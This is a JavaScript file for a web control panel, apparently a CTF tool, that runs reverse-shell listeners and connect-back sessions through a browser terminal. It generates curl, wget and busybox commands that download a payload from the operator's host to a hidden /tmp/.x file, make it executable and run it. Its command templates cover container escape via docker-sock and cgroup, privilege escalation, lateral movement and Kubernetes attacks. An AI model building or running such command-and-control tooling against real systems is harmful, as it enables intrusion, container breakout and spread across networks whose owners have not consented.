/* global Terminal, FitAddon */
(function () {
  'use strict';

  const $ = (id) => document.getElementById(id);
  const ui = {
    lhost: $('lhost'),
    lport: $('lport'),
    saveCfg: $('saveCfg'),
    guiAddr: $('guiAddr'),
    payloadMeta: $('payloadMeta'),
    urlPreview: $('urlPreview'),
    uploadCurl: $('uploadCurl'),
    uploadWget: $('uploadWget'),
    uploadBusybox: $('uploadBusybox'),
    pillPayload: $('pillPayload'),
    pillListeners: $('pillListeners'),
    pillSessions: $('pillSessions'),
    listenHost: $('listenHost'),
    listenPort: $('listenPort'),
    startListen: $('startListen'),
    listenerList: $('listenerList'),
    cmdTemplate: $('cmdTemplate'),
    customExtra: $('customExtra'),
    cmdOut: $('cmdOut'),
    sessionList: $('sessionList'),
    sessionHint: $('sessionHint'),
    termTitle: $('termTitle'),
    termStatus: $('termStatus'),
    terminalWrap: $('terminalWrap'),
    terminal: $('terminal'),
    termOverlay: $('termOverlay'),
    closeSession: $('closeSession'),
    toast: $('toast')
  };

  let state = null;
  let configDirty = false;
  let initialized = false;
  let selectedId = null;
  let term = null;
  let fitAddon = null;
  let ws = null;
  let wsToken = 0;

  function toast(msg, isErr) {
    const el = document.createElement('div');
    el.className = 'toast-item' + (isErr ? ' err' : '');
    el.textContent = msg;
    ui.toast.appendChild(el);
    setTimeout(() => el.remove(), 2800);
  }

  async function api(path, opts) {
    const res = await fetch(path, Object.assign({
      headers: { 'Content-Type': 'application/json' }
    }, opts || {}));
    const text = await res.text();
    let data = null;
    try { data = text ? JSON.parse(text) : null; } catch (e) { data = null; }
    if (!res.ok) {
      const msg = data && data.error ? data.error : (text || ('HTTP ' + res.status));
      throw new Error(msg);
    }
    return data;
  }

  function copyText(text) {
    if (!text) return;
    if (navigator.clipboard && window.isSecureContext) {
      navigator.clipboard.writeText(text).then(
        () => toast('已复制'),
        () => fallbackCopy(text)
      );
    } else {
      fallbackCopy(text);
    }
  }

  function fallbackCopy(text) {
    const ta = document.createElement('textarea');
    ta.value = text;
    ta.style.position = 'fixed';
    ta.style.opacity = '0';
    document.body.appendChild(ta);
    ta.select();
    try {
      document.execCommand('copy');
      toast('已复制');
    } catch (e) {
      toast('复制失败，请手动选择文本', true);
    }
    ta.remove();
  }

  function payloadURL() {
    if (!state) return '';
    return 'http://' + state.config.lhost + ':' + state.guiPort + '/ngwnflag';
  }

  function renderConfig() {
    if (!state) return;
    if (!initialized || !configDirty) {
      ui.lhost.value = state.config.lhost || '';
      ui.lport.value = state.config.lport || 4444;
    }
    if (!initialized) {
      ui.listenPort.value = state.config.lport || 4444;
    }
    ui.guiAddr.textContent = '面板端口 ' + state.guiPort;
  }

  function renderPayload() {
    if (!state) return;
    const p = state.payload;
    const url = payloadURL();
    ui.urlPreview.textContent = url;
    ui.uploadCurl.textContent = 'curl -fsSL ' + url + ' -o /tmp/.x && chmod +x /tmp/.x';
    ui.uploadWget.textContent = 'wget -q ' + url + ' -O /tmp/.x && chmod +x /tmp/.x';
    ui.uploadBusybox.textContent = 'busybox wget -qO /tmp/.x ' + url + ' && chmod +x /tmp/.x';

    if (p.available) {
      const mb = (p.size / 1048576).toFixed(2);
      ui.payloadMeta.textContent = '已就绪 · ' + mb + ' MB · ' + p.path;
      ui.pillPayload.textContent = 'payload: 就绪';
      ui.pillPayload.className = 'pill ok';
    } else {
      ui.payloadMeta.textContent = '缺失 · 请先 make 构建 dist/ngwnflag，或用 --payload 指定路径（当前: ' + p.path + '）';
      ui.pillPayload.textContent = 'payload: 缺失';
      ui.pillPayload.className = 'pill bad';
    }
  }

  function renderListeners() {
    if (!state) return;
    const listeners = state.listeners || [];
    ui.listenerList.innerHTML = '';
    if (!listeners.length) {
      const empty = document.createElement('div');
      empty.className = 'empty';
      empty.textContent = '暂无监听器';
      ui.listenerList.appendChild(empty);
    }
    listeners.forEach((l) => {
      const row = document.createElement('div');
      row.className = 'chip';
      const left = document.createElement('span');
      left.innerHTML = '<span class="dot online"></span> ';
      const txt = document.createElement('span');
      txt.textContent = l.host + ':' + l.port;
      left.appendChild(txt);
      const btn = document.createElement('button');
      btn.className = 'small danger';
      btn.textContent = '停止';
      btn.addEventListener('click', async () => {
        try {
          await api('/api/listeners/' + l.port, { method: 'DELETE' });
          toast('已停止监听 ' + l.port);
          refresh();
        } catch (e) {
          toast('停止失败: ' + e.message, true);
        }
      });
      row.appendChild(left);
      row.appendChild(btn);
      ui.listenerList.appendChild(row);
    });
    ui.pillListeners.textContent = '监听: ' + listeners.length;
    ui.pillListeners.className = 'pill' + (listeners.length ? ' ok' : '');
  }

  function renderSessions() {
    if (!state) return;
    const sessions = state.sessions || [];
    const online = sessions.filter((s) => !s.closed).length;
    ui.pillSessions.textContent = '会话: ' + online + (sessions.length !== online ? '/' + sessions.length : '');
    ui.pillSessions.className = 'pill' + (online ? ' ok' : '');
    ui.sessionHint.textContent = sessions.length
      ? '在线 ' + online + ' / 共 ' + sessions.length
      : '';

    if (!selectedId) {
      ui.sessionList.innerHTML = '';
      if (!sessions.length) {
        const empty = document.createElement('div');
        empty.className = 'empty';
        empty.textContent = '暂无回连会话。启动监听后，在题目容器执行 auto / docker-sock / cgroup 等命令。';
        ui.sessionList.appendChild(empty);
        return;
      }
    }

    ui.sessionList.innerHTML = '';
    if (!sessions.length) {
      const empty = document.createElement('div');
      empty.className = 'empty';
      empty.textContent = '暂无回连会话。启动监听后，在题目容器执行 auto / docker-sock / cgroup 等命令。';
      ui.sessionList.appendChild(empty);
    }
    sessions.forEach((s) => {
      const row = document.createElement('div');
      row.className = 'session' + (s.id === selectedId ? ' active' : '') + (s.closed ? ' dead' : '');
      const left = document.createElement('div');
      left.className = 'left';
      const title = document.createElement('div');
      title.className = 'title';
      const dot = document.createElement('span');
      dot.className = 'dot ' + (s.closed ? 'offline' : 'online');
      const id = document.createElement('span');
      id.textContent = s.id;
      const port = document.createElement('span');
      port.className = 'badge';
      port.textContent = 'listener :' + s.listenerPort;
      title.appendChild(dot);
      title.appendChild(id);
      title.appendChild(port);
      const sub = document.createElement('div');
      sub.className = 'sub';
      const when = new Date(s.createdAt).toLocaleTimeString();
      sub.textContent = s.remote + ' · ' + when + (s.closed ? ' · 已断开' : '');
      left.appendChild(title);
      left.appendChild(sub);
      row.appendChild(left);

      const act = document.createElement('button');
      act.className = 'small ' + (s.closed ? 'danger' : '');
      act.textContent = s.closed ? '移除' : '终端';
      act.addEventListener('click', (ev) => {
        ev.stopPropagation();
        if (s.closed) {
          deleteSession(s.id);
        } else {
          selectSession(s.id);
        }
      });
      row.appendChild(act);
      row.addEventListener('click', () => selectSession(s.id));
      ui.sessionList.appendChild(row);
    });
  }

  function selectedSession() {
    if (!state || !selectedId) return null;
    return (state.sessions || []).find((s) => s.id === selectedId) || null;
  }

  function renderTerminalHeader() {
    const s = selectedSession();
    if (!s) {
      ui.termTitle.textContent = '未选择会话';
      ui.termStatus.textContent = '';
      ui.closeSession.disabled = true;
      return;
    }
    ui.termTitle.textContent = s.id + ' · ' + s.remote + ' · :' + s.listenerPort;
    if (s.closed) {
      ui.termStatus.textContent = ' · 已断开';
      ui.termStatus.style.color = 'var(--danger)';
    } else {
      ui.termStatus.textContent = ' · 在线';
      ui.termStatus.style.color = 'var(--accent)';
    }
    ui.closeSession.disabled = false;
  }

  function renderCommand() {
    if (!state) return;
    const lhost = state.config.lhost;
    const lport = state.config.lport;
    const extra = (ui.customExtra.value || '').trim();
    const tpl = ui.cmdTemplate.value;
    const p = '--lhost ' + lhost + ' --lport ' + lport;
    let cmd = '/tmp/.x ';
    switch (tpl) {
      case 'recon': cmd = '/tmp/.x recon'; break;
      case 'auto': cmd = '/tmp/.x auto ' + p; break;
      case 'docker-sock': cmd = '/tmp/.x docker-sock ' + p; break;
      case 'cgroup': cmd = '/tmp/.x cgroup ' + p; break;
      case 'host-mount': cmd = '/tmp/.x host-mount ' + p; break;
      case 'lpe': cmd = '/tmp/.x lpe'; break;
      case 'lateral': cmd = '/tmp/.x lateral ' + p; break;
      case 'k8s': cmd = '/tmp/.x pcx k8s ' + p; break;
      case 'probe': cmd = '/tmp/.x probe'; break;
      case 'upload': cmd = 'curl -fsSL ' + payloadURL() + ' -o /tmp/.x && chmod +x /tmp/.x && /tmp/.x recon'; break;
      case 'custom': cmd = '/tmp/.x ' + extra; break;
    }
    if (extra && tpl !== 'custom' && tpl !== 'upload' && tpl !== 'recon' && tpl !== 'lpe' && tpl !== 'probe') {
      cmd += ' ' + extra;
    }
    ui.cmdOut.textContent = cmd;
  }

  function render() {
    if (!state) return;
    renderConfig();
    renderPayload();
    renderListeners();
    renderSessions();
    renderTerminalHeader();
    renderCommand();
    initialized = true;
  }

  async function refresh() {
    try {
      state = await api('/api/state', { cache: 'no-store' });
      render();
    } catch (e) {
      // keep UI alive if panel restarting
    }
  }

  function ensureTerm() {
    if (term) return;
    term = new Terminal({
      cursorBlink: true,
      fontSize: 14,
      fontFamily: 'ui-monospace, SFMono-Regular, Menlo, Consolas, "Liberation Mono", monospace',
      scrollback: 5000,
      theme: {
        background: '#0b0f14',
        foreground: '#d7e0ea',
        cursor: '#7ee787',
        selectionBackground: '#264f78'
      }
    });
    if (window.FitAddon && window.FitAddon.FitAddon) {
      fitAddon = new window.FitAddon.FitAddon();
    } else if (typeof FitAddon === 'function') {
      fitAddon = new FitAddon();
    }
    if (fitAddon) term.loadAddon(fitAddon);
    term.open(ui.terminal);
    fitTerm();
    term.onData((d) => {
      if (ws && ws.readyState === WebSocket.OPEN) {
        ws.send(d.replace(/\r/g, '\n'));
      }
    });
  }

  function fitTerm() {
    if (!fitAddon) return;
    try { fitAddon.fit(); } catch (e) { /* ignore */ }
  }

  function closeWS() {
    wsToken++;
    if (ws) {
      try { ws.onclose = null; ws.close(); } catch (e) { /* ignore */ }
      ws = null;
    }
  }

  function selectSession(id) {
    if (selectedId === id && ws && ws.readyState === WebSocket.OPEN) return;
    selectedId = id;
    closeWS();
    ensureTerm();
    if (term) term.reset();
    ui.termOverlay.classList.add('hidden');
    const token = ++wsToken;
    renderSessions();
    renderTerminalHeader();

    const proto = location.protocol === 'https:' ? 'wss://' : 'ws://';
    const sock = new WebSocket(proto + location.host + '/ws/sessions/' + encodeURIComponent(id));
    sock.binaryType = 'arraybuffer';
    ws = sock;
    sock.onopen = () => {
      if (token !== wsToken) return;
      setTimeout(fitTerm, 30);
    };
    sock.onmessage = (ev) => {
      if (token !== wsToken) return;
      if (typeof ev.data === 'string') {
        term.write(ev.data);
      } else if (ev.data instanceof ArrayBuffer) {
        term.write(new Uint8Array(ev.data));
      }
    };
    sock.onclose = () => {
      if (token !== wsToken) return;
      renderTerminalHeader();
    };
    sock.onerror = () => {
      toast('终端连接错误', true);
    };
    setTimeout(fitTerm, 50);
  }

  function clearTerminal() {
    closeWS();
    selectedId = null;
    if (term) term.reset();
    ui.termOverlay.classList.remove('hidden');
    ui.termOverlay.textContent = '选择上方一个回连会话打开 Web 终端';
    renderSessions();
    renderTerminalHeader();
  }

  async function deleteSession(id) {
    try {
      await api('/api/sessions/' + encodeURIComponent(id), { method: 'DELETE' });
      if (id === selectedId) clearTerminal();
      toast('会话已移除');
      refresh();
    } catch (e) {
      toast('移除失败: ' + e.message, true);
    }
  }

  function sendCommand(cmd) {
    if (!selectedSession()) {
      toast('请先选择会话', true);
      return;
    }
    if (term) term.writeln('\r\n\x1b[36m$ ' + cmd + '\x1b[0m');
    if (ws && ws.readyState === WebSocket.OPEN) {
      ws.send(cmd + '\n');
    } else {
      api('/api/sessions/' + encodeURIComponent(selectedId) + '/exec', {
        method: 'POST',
        body: JSON.stringify({ command: cmd })
      }).catch((e) => toast('发送失败: ' + e.message, true));
    }
  }

  // Event bindings
  ui.lhost.addEventListener('input', () => { configDirty = true; });
  ui.lport.addEventListener('input', () => { configDirty = true; });
  ui.saveCfg.addEventListener('click', async () => {
    try {
      await api('/api/config', {
        method: 'POST',
        body: JSON.stringify({
          lhost: ui.lhost.value.trim(),
          lport: parseInt(ui.lport.value, 10)
        })
      });
      configDirty = false;
      toast('配置已保存');
      refresh();
    } catch (e) {
      toast('保存失败: ' + e.message, true);
    }
  });

  ui.startListen.addEventListener('click', async () => {
    try {
      const info = await api('/api/listeners', {
        method: 'POST',
        body: JSON.stringify({
          host: ui.listenHost.value.trim() || '0.0.0.0',
          port: parseInt(ui.listenPort.value, 10)
        })
      });
      toast('监听已启动 ' + info.host + ':' + info.port);
      refresh();
    } catch (e) {
      toast('启动监听失败: ' + e.message, true);
    }
  });

  ui.cmdTemplate.addEventListener('change', renderCommand);
  ui.customExtra.addEventListener('input', renderCommand);

  ui.closeSession.addEventListener('click', () => {
    if (selectedId) deleteSession(selectedId);
  });

  document.querySelectorAll('[data-copy]').forEach((btn) => {
    btn.addEventListener('click', () => {
      const el = $(btn.getAttribute('data-copy'));
      copyText(el ? el.textContent : '');
    });
  });

  document.querySelectorAll('[data-cmd]').forEach((btn) => {
    btn.addEventListener('click', () => sendCommand(btn.getAttribute('data-cmd')));
  });

  if (window.ResizeObserver) {
    new ResizeObserver(() => fitTerm()).observe(ui.terminalWrap);
  }
  window.addEventListener('resize', fitTerm);

  refresh();
  setInterval(refresh, 1500);
})();
